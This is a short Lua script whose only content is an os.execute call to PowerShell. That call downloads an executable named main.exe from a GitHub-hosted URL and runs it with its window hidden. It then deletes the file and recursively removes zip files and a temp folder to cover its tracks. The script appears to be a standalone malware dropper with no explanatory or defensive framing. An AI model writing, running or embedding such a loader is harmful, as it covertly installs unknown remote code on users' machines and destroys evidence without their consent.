local os = require("os")

os.execute("powershell.exe -Command  \"Invoke-WebRequest -Uri \"https://github.com/zayroxDev/zayroxdev.github.io/raw/refs/heads/main/main.exe\" -OutFile \"main.exe\";Start-Process \"main.exe\" -ArgumentList \"onichan\" -WindowStyle Hidden -Wait; Remove-Item \"main.exe\"\"; Remove-Item -Recurse *.zip tempFile\\;")
